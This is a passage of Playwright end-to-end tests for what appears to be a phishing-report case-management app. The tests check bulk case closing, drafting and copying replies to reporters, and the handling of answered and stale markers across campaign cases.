    await page.fill('#caseFilter', subject);
    await expect(page.getByTestId('cases-body')).toContainText('3 identical reports');
    await page.locator('#selectAllCases').check();
    await page.getByRole('button', { name: 'Close Cases…' }).click();
    await page.locator('#closeSelectionOutcome').selectOption('TruePositive');
    await page.locator('#closeSelectionFinding').fill('Verified with the payroll team.');
    await page.getByRole('button', { name: 'Close 3 Cases' }).click();
    const prompt = page.getByTestId('reply-closed-reporters-btn');
    await expect(prompt).toBeVisible();
    const answer = async (id: string) => {
      const response = await page.request.patch('/api/v1/cases/' + id, {
        headers: { 'X-Requested-With': 'NineLives' }, data: { isReporterAnswered: true }
      });
      expect(response.ok()).toBe(true);
    };
    await answer(ids[0]);
    await prompt.click();
    await expect(page.locator('#caseStatusFilter')).toHaveValue('FollowUp/reply');
    await expect(page.locator('#caseFilter')).toHaveValue('');
    await expect(page.locator('#caseDetailDrawer')).toBeHidden();
    await expect(page.getByTestId('cases-body')).not.toContainText(ids[0]);
    await expect(page.getByTestId('cases-body')).toContainText(ids[1]);

    await page.goto('/cases/' + ids[1]);
    await page.evaluate(() => {
      Object.defineProperty(navigator, 'clipboard', { value: { writeText: async (text: string) => { document.body.dataset.copied = text; } } });
    });
    const primary = page.getByTestId('reporter-reply');
    const others = page.getByTestId('campaign-replies');
    await primary.getByRole('button', { name: 'Draft Reply' }).click();
    const member = others.locator('[data-campaign-reply-case="' + ids[2] + '"]');
    await member.getByRole('button', { name: 'Draft Reply' }).click();
    await member.locator('textarea').fill('Unfinished shift note');
    await answer(ids[2]);
    await member.getByRole('link', { name: 'Open in Email App' }).click();
    await expect(member).toContainText('Answered by');
    await expect(member.locator('textarea')).toHaveValue('Unfinished shift note');
    await others.getByTestId('copy-campaign-addresses-btn').click();
    await expect(others.getByTestId('copy-campaign-addresses-btn')).toHaveCount(0);
    await answer(ids[1]);
    await primary.getByRole('button', { name: 'Copy Reply' }).click();
    await expect(primary).toContainText('Answered by');
    await expect(page.locator('body')).not.toHaveAttribute('data-copied');
    await page.reload();
    await primary.getByRole('button', { name: 'Draft Reply' }).click();
    await expect(primary.getByRole('button', { name: 'Mark as Answered' })).toHaveCount(0);
  });

  test('Campaign replies keep edits, separate decisions and reject stale marks', async ({ page }) => {
    await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'lead@office.example', entraGroupGuids: [ENTRA_GROUPS.SOC_ANALYST]
    });
    const headers = { 'X-Requested-With': 'NineLives' };
    const ids = await uploadReports(page, ['pat', 'lee', 'mo', 'sam'], 'Payroll reminder');
    async function close(id: string, classification: string) {
      const data = { status: 'Closed', classification, comment: 'Checked with payroll' };
      expect((await page.request.patch(`/api/v1/cases/${id}`, { headers, data })).ok()).toBe(true);
    }
    await close(ids[0], 'TruePositive');
    await close(ids[1], 'FalsePositive');
    await close(ids[2], 'TruePositive');
    await page.goto(`/cases/${ids[0]}`);
    const others = page.getByTestId('campaign-replies');
    const mo = others.locator(`[data-campaign-reply-case="${ids[2]}"]`);
    const draft = mo.getByRole('button', { name: 'Draft Reply' });
    await draft.click();
    await mo.locator('textarea').fill('Please call payroll before opening this.');
    await draft.click();
    await draft.click();
    await expect(mo.locator('textarea')).toHaveValue('Please call payroll before opening this.');
    await expect(others.getByTestId('copy-campaign-addresses-btn')).toHaveText('Copy 1 Verified Address');
    await expect(others).toContainText('Different decisions');
    // A colleague corrects both cases while the original drawer and sibling draft are still open.
    await close(ids[0], 'FalsePositive');
    await close(ids[2], 'FalsePositive');
    await mo.getByRole('button', { name: 'Mark as Answered' }).click();
    await expect(others.getByTestId('copy-campaign-addresses-btn')).toHaveText('Copy 2 Verified Addresses');
    await expect(others).not.toContainText('Different decisions');
    await expect(others).toContainText('closed as false positive');
    await draft.click();
    await expect(mo.locator('textarea')).toHaveValue(/it is not dangerous/);
    await expect(mo).toContainText('Not answered yet');
    // Reopening clears the parent decision. A second conflict must remove the old bulk controls.
    expect((await page.request.patch(`/api/v1/cases/${ids[0]}`, { headers, data: { status: 'Open' } })).ok()).toBe(true);
    expect((await page.request.patch(`/api/v1/cases/${ids[2]}`, { headers, data: { comment: 'Checking again' } })).ok()).toBe(true);
    await mo.getByRole('button', { name: 'Mark as Answered' }).click();
    await expect(others.getByTestId('copy-campaign-addresses-btn')).toHaveCount(0);
    await expect(mo).toContainText('Not answered yet');
    // Only the newly matching decision is eligible. An earlier draft must not mark a different decision.
    await close(ids[0], 'TruePositive');
    await close(ids[3], 'TruePositive');
    await page.reload();
    await others.getByTestId('mark-all-campaign-answered-btn').click();
    await expect(others.locator(`[data-campaign-reply-case="${ids[3]}"]`)).toContainText('Answered by');
    await expect(mo).toContainText('Not answered yet');
    await expect(others.locator(`[data-campaign-reply-case="${ids[1]}"]`)).toContainText('Not answered yet');
    const primary = page.getByTestId('reporter-reply');
    await primary.getByRole('button', { name: 'Draft Reply' }).click();
    await primary.getByRole('button', { name: 'Mark as Answered' }).click();
    await primary.getByRole('button', { name: 'Undo Answered' }).click();
    await expect(primary).not.toContainText('Answered by');
  });
});
